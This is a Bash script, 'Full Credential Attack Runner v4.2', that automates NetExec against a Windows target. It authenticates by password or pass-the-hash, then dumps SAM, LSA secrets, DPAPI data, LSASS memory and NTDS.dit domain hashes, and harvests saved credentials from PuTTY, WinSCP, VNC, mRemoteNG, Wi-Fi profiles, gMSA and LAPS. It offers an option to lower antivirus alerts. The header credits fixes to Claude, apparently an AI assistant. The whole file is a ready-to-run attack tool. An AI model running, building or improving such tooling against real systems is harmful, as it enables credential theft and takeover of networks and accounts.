#!/bin/bash
# ============================================================
#  💀  Full Credential Attack Runner v4.2 — FIXED
#  NetExec (nxc) | All Modules
#  Author: @mohnad_style | Fixes: Claude
# ------------------------------------------------------------
#  v4.2 fixes over v4.1:
#   • Auth check no longer runs in a subshell  → IS_ADMIN / STEP persist
#   • Per-module status judged on MODULE output, not the SMB auth banner
#     (so not every step is falsely reported as "PWNED")
#   • skip_step now uses printf (no literal "%-30s")
#   • SAM / LSA use nxc (crackmapexec removed — deprecated/uninstalled)
#   • gMSA + LAPS use the ldap protocol (correct for nxc)
#   • "unrecognized arguments" / "not supported" → ERROR (not a pass)
#   • DONE is a neutral state, not counted as Passed
#   • null bytes stripped from captured output
# ============================================================

# ── Colors ──────────────────────────────────────────────────
RED='\033[0;31m';     GREEN='\033[0;32m';   YELLOW='\033[1;33m'
BLUE='\033[0;34m';    CYAN='\033[0;36m';    MAGENTA='\033[0;35m'
WHITE='\033[1;37m';   BOLD='\033[1m';       DIM='\033[2m';  RESET='\033[0m'

# ── Banner ───────────────────────────────────────────────────
banner(){
echo -e "${RED}${BOLD}"
cat << 'EOF'
  ██████╗██████╗ ███████╗██████╗      ██╗  ██╗██╗   ██╗███╗   ██╗████████╗███████╗██████╗
 ██╔════╝██╔══██╗██╔════╝██╔══██╗     ██║  ██║██║   ██║████╗  ██║╚══██╔══╝██╔════╝██╔══██╗
 ██║     ██████╔╝█████╗  ██║  ██║     ███████║██║   ██║██╔██╗ ██║   ██║   █████╗  ██████╔╝
 ██║     ██╔══██╗██╔══╝  ██║  ██║     ██╔══██║██║   ██║██║╚██╗██║   ██║   ██╔══╝  ██╔══██╗
 ╚██████╗██║  ██║███████╗██████╔╝     ██║  ██║╚██████╔╝██║ ╚████║   ██║   ███████╗██║  ██║
  ╚═════╝╚═╝  ╚═╝╚══════╝╚═════╝      ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═══╝   ╚═╝   ╚══════╝╚═╝  ╚═╝
EOF
echo -e "${RESET}"
echo -e "  ${DIM}${WHITE}💀  Full Credential Attack Chain v4.2 | NetExec (nxc) | @mohnad_style${RESET}"
echo -e "  ${DIM}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
echo ""
}

# ── Usage ────────────────────────────────────────────────────
usage(){
banner
echo -e "${WHITE}${BOLD}  Usage:${RESET}"
echo -e "    ${CYAN}$0 <IP> <USER> <PASSWORD|NTLM_HASH> [OPTIONS]${RESET}"
echo ""
echo -e "${WHITE}${BOLD}  Options:${RESET}"
echo -e "    ${YELLOW}--local-auth${RESET}          Authenticate as local user (disables domain modules)"
echo -e "    ${YELLOW}--no-lsass${RESET}            Skip LSASS dumps (reduces noise/AV triggers)"
echo -e "    ${YELLOW}--all${RESET}                 Run ALL modules (default behavior)"
echo -e "    ${YELLOW}--modules <m1,m2,..>${RESET}  Run specific modules only"
echo -e "    ${YELLOW}-o <dir>${RESET}              Save results to custom output directory"
echo ""
echo -e "${WHITE}${BOLD}  Available Modules:${RESET}"
echo -e "    ${DIM}sam, lsa, winlogon, dpapi, lsassy, nanodump, mremoteng, putty,"
echo -e "    notepadpp, powershell_history, winscp, vnc, wifi, backup_operator,"
echo -e "    ntds, gmsa, laps${RESET}"
echo ""
echo -e "${WHITE}${BOLD}  Examples:${RESET}"
echo -e "    ${GREEN}$0 192.168.1.10 administrator Password123${RESET}"
echo -e "    ${GREEN}$0 192.168.1.10 administrator aad3b435b51404eeaad3b435b51404ee:97db5c87465431b9${RESET}"
echo -e "    ${GREEN}$0 192.168.1.10 Administrator Password1 --local-auth --no-lsass -o /tmp/results${RESET}"
echo -e "    ${GREEN}$0 192.168.1.10 raj Password@1 --modules sam,lsa,laps${RESET}"
echo ""
exit 1
}

# ── Dependency check ─────────────────────────────────────────
command -v nxc &>/dev/null || { echo -e "${RED}[✗] 'nxc' (netexec) not installed. Install: pipx install netexec${RESET}"; exit 1; }

# ── Parse Args ───────────────────────────────────────────────
[[ $# -lt 3 ]] && usage

IP="$1"; USER="$2"; SECRET="$3"
LOCAL_AUTH=0; NO_LSASS=0; OUTDIR=""; CUSTOM_MODULES=""

shift 3
while [[ $# -gt 0 ]]; do
    case "$1" in
        --local-auth)         LOCAL_AUTH=1 ;;
        --no-lsass)           NO_LSASS=1 ;;
        --all)                ;;  # default, no-op
        --modules)            shift; CUSTOM_MODULES="$1" ;;
        -o)                   shift; OUTDIR="$1" ;;
        -h|--help)            usage ;;
        *) echo -e "${RED}[!] Unknown option: $1${RESET}"; usage ;;
    esac
    shift
done

# ── Detect Hash vs Password (32hex | LM:NT | :NT) ────────────
if [[ "$SECRET" =~ ^[a-fA-F0-9]{32}$ ]] || \
   [[ "$SECRET" =~ ^[a-fA-F0-9]{32}:[a-fA-F0-9]{32}$ ]] || \
   [[ "$SECRET" =~ ^:[a-fA-F0-9]{32}$ ]]; then
    AUTH_TYPE="-H"; AUTH_LABEL="NTLM HASH"
else
    AUTH_TYPE="-p"; AUTH_LABEL="PASSWORD"
fi

AUTH_FLAG=""
[[ $LOCAL_AUTH -eq 1 ]] && AUTH_FLAG="--local-auth"

# ── Output directory ─────────────────────────────────────────
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
[[ -z "$OUTDIR" ]] && OUTDIR="./nxc_results_${IP}_${TIMESTAMP}"
mkdir -p "$OUTDIR"
LOGFILE="$OUTDIR/full_chain.log"

# ── Module selection ─────────────────────────────────────────
ALL_MODULES=(sam lsa winlogon dpapi lsassy nanodump mremoteng putty
             notepadpp powershell_history winscp vnc wifi
             backup_operator ntds gmsa laps)

if [[ -n "$CUSTOM_MODULES" ]]; then
    IFS=',' read -ra RUN_MODULES <<< "$CUSTOM_MODULES"
else
    RUN_MODULES=("${ALL_MODULES[@]}")
fi

should_run(){ local m="$1"; printf '%s\n' "${RUN_MODULES[@]}" | grep -qx "$m"; }

# ── Globals ──────────────────────────────────────────────────
STEP=0; TOTAL_STEPS=0
PASS_COUNT=0; FAIL_COUNT=0; SKIP_COUNT=0; DONE_COUNT=0
declare -A RESULTS
LAST_STATUS=""   # set by run_step (no subshell needed)
IS_ADMIN=0       # set to 1 only by the AUTH check
IS_DOMAIN=0
[[ $LOCAL_AUTH -eq 0 ]] && IS_DOMAIN=1

# Count total steps upfront (approximate; runtime skips may lower it)
count_steps(){
    local count=2  # auth check + WinRM check (both always run)
    for m in "${RUN_MODULES[@]}"; do
        case "$m" in
            lsassy|nanodump) [[ $NO_LSASS -eq 1 ]] && continue ;;
            ntds|gmsa|laps)  [[ $IS_DOMAIN -eq 0 ]] && continue ;;
        esac
        ((count++))
    done
    echo $count
}
TOTAL_STEPS=$(count_steps)

# ── Result analysis for a MODULE (auth banner stripped) ──────
analyze_module(){
    local plain="$1" body
    # Drop the generic SMB auth banner so "(Pwn3d!)" doesn't dominate every step
    body=$(printf '%s\n' "$plain" | grep -v "Pwn3d!" | grep -viE "\[\*\] (Windows|Windows Server).*Build")

    if printf '%s' "$plain" | grep -qiE "couldn't execute|command not found|no such file or directory"; then
        echo "TOOL_MISSING"
    elif printf '%s' "$plain" | grep -qiE "unrecognized arguments|not supported|No module named"; then
        echo "ERROR"
    elif printf '%s' "$body" | grep -qiE "traceback|exception"; then
        echo "ERROR"
    elif printf '%s' "$plain" | grep -qiE "STATUS_LOGON_FAILURE|STATUS_ACCESS_DENIED|\[-\] Login failed|\[-\] Authentication failed"; then
        echo "AUTH_FAILED"
    elif printf '%s' "$body" | grep -qiE "\[-\].*(fail|error|couldn't|could not|denied)"; then
        echo "FAILED"
    elif printf '%s' "$body" | grep -qE "\[\+\]"; then
        echo "SUCCESS"
    elif printf '%s' "$body" | grep -qE "\[-\]"; then
        echo "FAILED"
    else
        echo "DONE"   # module ran, no clear data
    fi
}

# ── Helper: run_step (NO subshell — sets LAST_STATUS global) ─
run_step(){
    local title="$1" icon="$2" color="$3" mode="${5:-module}"
    local -n _cmd_arr=$4
    ((STEP++))

    echo -e "\n${color}${BOLD}"
    echo   "  ┌──────────────────────────────────────────────────────────────────┐"
    printf "  │  %s  Step %02d/%02d  │  %-46s│\n" "$icon" "$STEP" "$TOTAL_STEPS" "$title"
    echo   "  └──────────────────────────────────────────────────────────────────┘"
    echo -e "${RESET}"

    echo -e "  ${DIM}[CMD]${RESET} ${WHITE}${_cmd_arr[*]}${RESET}"
    echo -e "${DIM}  ────────────────────────────────────────────────────────────────────${RESET}"

    local tmpfile; tmpfile=$(mktemp /tmp/nxc_step_XXXXXX)

    # PYTHONUNBUFFERED=1 forces Python (nxc) to flush output immediately.
    # Without it, nxc's rich library buffers inside the PTY and the output
    # can be lost when unbuffer/script closes the PTY before the flush.
    if command -v unbuffer &>/dev/null; then
        PYTHONUNBUFFERED=1 unbuffer "${_cmd_arr[@]}" 2>&1 | tee "$tmpfile"
    elif command -v script &>/dev/null; then
        local cmd_str; printf -v cmd_str '%q ' "${_cmd_arr[@]}"
        PYTHONUNBUFFERED=1 script -q -c "$cmd_str" /dev/null 2>&1 | tee "$tmpfile"
    else
        # No PTY tool — colors lost but output is reliable
        PYTHONUNBUFFERED=1 "${_cmd_arr[@]}" 2>&1 | tee "$tmpfile"
    fi

    # strip ANSI codes + null bytes
    local plain; plain=$(sed 's/\x1b\[[0-9;]*m//g' "$tmpfile" | tr -d '\000')
    { echo "=== Step $STEP: $title ==="; echo "${_cmd_arr[*]}"; cat "$tmpfile"; echo ""; } >> "$LOGFILE"
    rm -f "$tmpfile"

    echo -e "${DIM}  ────────────────────────────────────────────────────────────────────${RESET}"

    if [[ "$mode" == "auth" ]]; then
        # Auth check: Pwn3d! = admin; [+] login = success (non-admin); explicit fail; empty = no response
        if printf '%s' "$plain" | grep -qi "Pwn3d!"; then
            LAST_STATUS="PWNED"; IS_ADMIN=1
            echo -e "  ${GREEN}${BOLD}[👑] PWNED — Admin access confirmed!${RESET}"
            RESULTS["$title"]="${GREEN}${BOLD}👑 PWNED${RESET}"; ((PASS_COUNT++))
        elif printf '%s' "$plain" | grep -qiE "\[\+\]"; then
            LAST_STATUS="SUCCESS"
            echo -e "  ${GREEN}${BOLD}[✔] AUTH OK${RESET} — valid credentials (non-admin)"
            RESULTS["$title"]="${GREEN}✔ AUTH OK${RESET}"; ((PASS_COUNT++))
        elif printf '%s' "$plain" | grep -qiE "STATUS_LOGON_FAILURE|STATUS_ACCESS_DENIED|\[-\] Login failed|\[-\] Authentication failed|\[-\].*\\\\"; then
            LAST_STATUS="AUTH_FAILED"
            echo -e "  ${RED}${BOLD}[✗] AUTH FAILED${RESET} — credentials rejected"
            RESULTS["$title"]="${RED}✗ AUTH FAILED${RESET}"; ((FAIL_COUNT++))
        else
            # Empty or unclear output — NOT a confirmed auth failure
            LAST_STATUS="NO_RESPONSE"
            echo -e "  ${YELLOW}[!] NO RESPONSE${RESET} — target returned no output"
            RESULTS["$title"]="${YELLOW}! NO RESPONSE${RESET}"; ((FAIL_COUNT++))
        fi
        return
    fi

    # Module mode
    LAST_STATUS=$(analyze_module "$plain")
    case "$LAST_STATUS" in
        SUCCESS)
            echo -e "  ${GREEN}${BOLD}[✔] SUCCESS${RESET} — $title"
            RESULTS["$title"]="${GREEN}✔ SUCCESS${RESET}"; ((PASS_COUNT++)) ;;
        FAILED)
            echo -e "  ${RED}${BOLD}[✗] FAILED${RESET} — $title (module ran but failed)"
            RESULTS["$title"]="${RED}✗ FAILED${RESET}"; ((FAIL_COUNT++)) ;;
        AUTH_FAILED)
            echo -e "  ${RED}${BOLD}[✗] AUTH FAILED${RESET} — $title"
            RESULTS["$title"]="${RED}✗ AUTH FAILED${RESET}"; ((FAIL_COUNT++)) ;;
        TOOL_MISSING)
            echo -e "  ${RED}${BOLD}[✗] TOOL MISSING${RESET} — $title"
            RESULTS["$title"]="${RED}✗ TOOL MISSING${RESET}"; ((FAIL_COUNT++)) ;;
        ERROR)
            echo -e "  ${YELLOW}[!] ERROR${RESET} — $title (bad args / unsupported)"
            RESULTS["$title"]="${YELLOW}! ERROR${RESET}"; ((FAIL_COUNT++)) ;;
        *)
            echo -e "  ${CYAN}[~] DONE${RESET} — $title ran, no data returned"
            RESULTS["$title"]="${CYAN}~ DONE${RESET}"; ((DONE_COUNT++)) ;;
    esac
}

# ── Smart skip messages (printf, not echo) ───────────────────
skip_step(){
    local title="$1" icon="$2" reason="$3"
    ((SKIP_COUNT++))
    printf "  ${DIM}%s  %-30s → ⏭  Skipped: %s${RESET}\n" "$icon" "$title" "$reason"
    RESULTS["$title"]="${DIM}⏭ SKIPPED: $reason${RESET}"
}

# ════════════════════════════════════════════════════════════
# ══  MAIN                                                   ══
# ════════════════════════════════════════════════════════════
banner

echo -e "${WHITE}${BOLD}"
echo "  ╔══════════════════════════════════════════════════════════════════╗"
echo "  ║                    🎯  MISSION BRIEFING                          ║"
echo "  ╚══════════════════════════════════════════════════════════════════╝"
echo -e "${RESET}"
echo -e "  ${DIM}Target IP     :${RESET}  ${CYAN}${BOLD}$IP${RESET}"
echo -e "  ${DIM}Username      :${RESET}  ${WHITE}$USER${RESET}"
if [[ "$AUTH_TYPE" == "-H" ]]; then
    echo -e "  ${DIM}Auth Type     :${RESET}  ${MAGENTA}${BOLD}NTLM HASH${RESET} ${DIM}(Pass-the-Hash)${RESET}"
    echo -e "  ${DIM}Hash          :${RESET}  ${YELLOW}$SECRET${RESET}"
else
    echo -e "  ${DIM}Auth Type     :${RESET}  ${GREEN}${BOLD}PASSWORD${RESET}"
    echo -e "  ${DIM}Password      :${RESET}  ${YELLOW}$SECRET${RESET}"
fi
echo -e "  ${DIM}Local Auth    :${RESET}  $( [[ $LOCAL_AUTH -eq 1 ]] && echo "${RED}${BOLD}YES${RESET} ${DIM}(domain modules disabled)${RESET}" || echo "${DIM}NO (domain context)${RESET}" )"
echo -e "  ${DIM}LSASS Dumps   :${RESET}  $( [[ $NO_LSASS -eq 1 ]] && echo "${YELLOW}DISABLED${RESET}" || echo "${DIM}Enabled${RESET}" )"
echo -e "  ${DIM}Output Dir    :${RESET}  ${DIM}$OUTDIR${RESET}"
echo -e "  ${DIM}Log File      :${RESET}  ${DIM}$LOGFILE${RESET}"
echo -e "  ${DIM}Total Steps   :${RESET}  ${WHITE}${BOLD}$TOTAL_STEPS${RESET}"
echo ""

echo -e "${BLUE}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
echo -e "${BLUE}${BOLD}  ⚔  STARTING ATTACK CHAIN${RESET}"
echo -e "${BLUE}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"

# ── STEP 0: SMB Auth Check (with retry on empty output) ──────
cmd_auth=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG)
run_step "SMB Auth Check" "🔐" "$CYAN" cmd_auth auth

# If target returned nothing, retry up to 2 more times (first nxc call to a
# new host can silently produce empty output due to slow SMB negotiation)
AUTH_RETRIES=0
while [[ "$LAST_STATUS" == "NO_RESPONSE" && $AUTH_RETRIES -lt 2 ]]; do
    ((AUTH_RETRIES++))
    echo -e "  ${YELLOW}[↻] Retry $AUTH_RETRIES/2${RESET} — waiting 3s before retrying..."
    sleep 3
    ((STEP--))  # reuse same step number
    run_step "SMB Auth Check (retry $AUTH_RETRIES)" "🔐" "$CYAN" cmd_auth auth
done

if [[ "$LAST_STATUS" == "AUTH_FAILED" ]]; then
    echo ""
    echo -e "${RED}${BOLD}"
    echo "  ╔══════════════════════════════════════════════════════╗"
    echo "  ║  ⛔  AUTHENTICATION FAILED — ABORTING CHAIN         ║"
    echo "  ╚══════════════════════════════════════════════════════╝"
    echo -e "${RESET}"
    echo -e "  ${DIM}Credentials rejected by $IP — check username/password/hash.${RESET}"
    echo -e "  ${DIM}Log saved to: $LOGFILE${RESET}"
    exit 1
elif [[ "$LAST_STATUS" == "NO_RESPONSE" ]]; then
    echo ""
    echo -e "${YELLOW}${BOLD}"
    echo "  ╔══════════════════════════════════════════════════════╗"
    echo "  ║  ⚠  TARGET UNREACHABLE — ABORTING CHAIN             ║"
    echo "  ╚══════════════════════════════════════════════════════╝"
    echo -e "${RESET}"
    echo -e "  ${DIM}$IP returned no output after 3 attempts. Check:${RESET}"
    echo -e "  ${DIM}  • Is the target online?  (ping $IP)${RESET}"
    echo -e "  ${DIM}  • Is SMB open?           (nxc smb $IP)${RESET}"
    echo -e "  ${DIM}  • VPN still connected?${RESET}"
    echo -e "  ${DIM}Log saved to: $LOGFILE${RESET}"
    exit 1
fi

echo -e "\n  ${DIM}Admin status:${RESET} $( [[ $IS_ADMIN -eq 1 ]] && echo "${GREEN}${BOLD}YES (Pwn3d!)${RESET}" || echo "${YELLOW}No admin rights — admin-only modules will be skipped${RESET}" )"

# ════════════════════════════════════════════════════════════
# ═  MODULES                                                 ═
# ════════════════════════════════════════════════════════════

if should_run sam; then
    if [[ $IS_ADMIN -eq 1 ]]; then
        cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG --sam)
        run_step "SAM Database Dump" "🗄" "$YELLOW" cmd
    else
        skip_step "SAM Database Dump" "🗄" "requires admin (Pwn3d!)"
    fi
fi

if should_run lsa; then
    if [[ $IS_ADMIN -eq 1 ]]; then
        cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG --lsa)
        run_step "LSA Secrets Dump" "🔑" "$MAGENTA" cmd
    else
        skip_step "LSA Secrets Dump" "🔑" "requires admin (Pwn3d!)"
    fi
fi

if should_run winlogon; then
    cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M reg-winlogon)
    run_step "Winlogon Registry Dump" "🪟" "$YELLOW" cmd
fi

if should_run dpapi; then
    cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG --dpapi)
    run_step "DPAPI Credentials Dump" "🗝" "$CYAN" cmd
fi

if should_run lsassy; then
    if [[ $NO_LSASS -eq 1 ]]; then
        skip_step "LSASS Dump (lsassy)" "🧠" "--no-lsass flag set"
    elif [[ $IS_ADMIN -eq 1 ]]; then
        cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M lsassy)
        run_step "LSASS Dump (lsassy)" "🧠" "$RED" cmd
    else
        skip_step "LSASS Dump (lsassy)" "🧠" "requires admin (Pwn3d!)"
    fi
fi

if should_run nanodump; then
    if [[ $NO_LSASS -eq 1 ]]; then
        skip_step "LSASS Dump (nanodump)" "💉" "--no-lsass flag set"
    elif [[ $IS_ADMIN -eq 1 ]]; then
        cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M nanodump)
        run_step "LSASS Dump (nanodump)" "💉" "$RED" cmd
    else
        skip_step "LSASS Dump (nanodump)" "💉" "requires admin (Pwn3d!)"
    fi
fi

if should_run mremoteng; then
    cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M mremoteng)
    run_step "mRemoteNG Saved Creds" "🖥" "$GREEN" cmd
fi

if should_run putty; then
    cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M putty)
    run_step "PuTTY Private Keys" "🐢" "$CYAN" cmd
fi

if should_run notepadpp; then
    cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M notepad++)
    run_step "Notepad++ Session Logs" "📝" "$WHITE" cmd
fi

if should_run powershell_history; then
    cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M powershell_history)
    run_step "PowerShell Command History" "⚡" "$BLUE" cmd
fi

if should_run winscp; then
    cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M winscp)
    run_step "WinSCP Saved Sessions" "📂" "$CYAN" cmd
fi

if should_run vnc; then
    cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M vnc)
    run_step "VNC Password Dump" "👁" "$MAGENTA" cmd
fi

if should_run wifi; then
    if [[ $IS_ADMIN -eq 1 ]]; then
        cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG -M wifi)
        run_step "Wi-Fi Credentials" "📶" "$YELLOW" cmd
    else
        skip_step "Wi-Fi Credentials" "📶" "requires admin (Pwn3d!)"
    fi
fi

# WinRM check (always useful)
cmd_winrm=(nxc winrm "$IP" -u "$USER" $AUTH_TYPE "$SECRET" $AUTH_FLAG)
run_step "WinRM Access Check" "💻" "$GREEN" cmd_winrm auth

# ════════════════════════════════════════════════════════════
# ═  DOMAIN-ONLY MODULES (skipped with --local-auth)         ═
# ════════════════════════════════════════════════════════════
echo ""
if [[ $IS_DOMAIN -eq 0 ]]; then
    echo -e "  ${DIM}[ℹ] Local-auth mode — skipping domain-only modules (backup_operator, ntds, gmsa, laps)${RESET}"
    for m in backup_operator ntds gmsa laps; do
        should_run "$m" && skip_step "$m" "🏛" "--local-auth: domain modules disabled"
    done
else
    # Backup Operators (smb)
    if should_run backup_operator; then
        cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" -M backup_operator)
        run_step "Backup Operators Check" "🛡" "$YELLOW" cmd
    fi

    # NTDS.dit (smb, needs DA)
    if should_run ntds; then
        if [[ $IS_ADMIN -eq 1 ]]; then
            cmd=(nxc smb "$IP" -u "$USER" $AUTH_TYPE "$SECRET" --ntds)
            run_step "NTDS.dit Domain Hash Dump" "🏆" "$RED" cmd
        else
            skip_step "NTDS.dit Domain Hash Dump" "🏆" "requires domain admin (Pwn3d!)"
        fi
    fi

    # gMSA — LDAP protocol (NOT smb)
    if should_run gmsa; then
        cmd=(nxc ldap "$IP" -u "$USER" $AUTH_TYPE "$SECRET" --gmsa)
        run_step "gMSA Credentials" "⚙" "$MAGENTA" cmd
    fi

    # LAPS — LDAP protocol (NOT smb)
    if should_run laps; then
        cmd=(nxc ldap "$IP" -u "$USER" $AUTH_TYPE "$SECRET" -M laps)
        run_step "LAPS Local Admin Password" "🔒" "$GREEN" cmd
    fi
fi

# ════════════════════════════════════════════════════════════
# ═  SUMMARY                                                 ═
# ════════════════════════════════════════════════════════════
echo ""
echo -e "${WHITE}${BOLD}"
echo "  ╔══════════════════════════════════════════════════════════════════╗"
echo "  ║                    📊  ATTACK SUMMARY                            ║"
echo "  ╚══════════════════════════════════════════════════════════════════╝"
echo -e "${RESET}"
echo -e "  ${DIM}Target:${RESET} ${CYAN}$IP${RESET}   ${DIM}User:${RESET} ${WHITE}$USER${RESET}   ${DIM}Auth:${RESET} ${YELLOW}$AUTH_LABEL${RESET}"
echo -e "  ${DIM}Admin:${RESET}  $( [[ $IS_ADMIN -eq 1 ]] && echo "${GREEN}${BOLD}YES (Pwn3d!)${RESET}" || echo "${YELLOW}NO${RESET}" )   ${DIM}Domain context:${RESET} $( [[ $IS_DOMAIN -eq 1 ]] && echo "${GREEN}YES${RESET}" || echo "${YELLOW}NO${RESET}" )"
echo ""

declare -A STEP_ICONS=(
    ["SMB Auth Check"]="🔐"           ["SAM Database Dump"]="🗄"
    ["LSA Secrets Dump"]="🔑"          ["Winlogon Registry Dump"]="🪟"
    ["DPAPI Credentials Dump"]="🗝"    ["LSASS Dump (lsassy)"]="🧠"
    ["LSASS Dump (nanodump)"]="💉"     ["mRemoteNG Saved Creds"]="🖥"
    ["PuTTY Private Keys"]="🐢"        ["Notepad++ Session Logs"]="📝"
    ["PowerShell Command History"]="⚡" ["WinSCP Saved Sessions"]="📂"
    ["VNC Password Dump"]="👁"         ["Wi-Fi Credentials"]="📶"
    ["WinRM Access Check"]="💻"        ["Backup Operators Check"]="🛡"
    ["NTDS.dit Domain Hash Dump"]="🏆" ["gMSA Credentials"]="⚙"
    ["LAPS Local Admin Password"]="🔒"
)

for step_name in \
    "SMB Auth Check" "SAM Database Dump" "LSA Secrets Dump" \
    "Winlogon Registry Dump" "DPAPI Credentials Dump" \
    "LSASS Dump (lsassy)" "LSASS Dump (nanodump)" \
    "mRemoteNG Saved Creds" "PuTTY Private Keys" \
    "Notepad++ Session Logs" "PowerShell Command History" \
    "WinSCP Saved Sessions" "VNC Password Dump" "Wi-Fi Credentials" \
    "WinRM Access Check" "Backup Operators Check" \
    "NTDS.dit Domain Hash Dump" "gMSA Credentials" "LAPS Local Admin Password"
do
    [[ -z "${RESULTS[$step_name]+_}" ]] && continue
    icon="${STEP_ICONS[$step_name]:-•}"
    printf "  %s  %-35s → " "$icon" "$step_name"
    echo -e "${RESULTS[$step_name]}"
done

echo ""
echo -e "  ${GREEN}${BOLD}Passed: $PASS_COUNT${RESET}   ${RED}${BOLD}Failed: $FAIL_COUNT${RESET}   ${CYAN}Done: $DONE_COUNT${RESET}   ${DIM}Skipped: $SKIP_COUNT${RESET}"

echo ""
echo -e "${DIM}  ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RESET}"
echo -e "${DIM}  📁 Output:  $OUTDIR${RESET}"
echo -e "${DIM}  📋 Full log: $LOGFILE${RESET}"
echo -e "${DIM}  🗂  NXC logs: ~/.nxc/logs/${RESET}"

echo ""
echo -e "${GREEN}${BOLD}"
echo "  ╔══════════════════════════════════════════════════════╗"
echo "  ║  ✅  Attack Chain Complete — @mohnad_style           ║"
echo "  ╚══════════════════════════════════════════════════════╝"
echo -e "${RESET}"
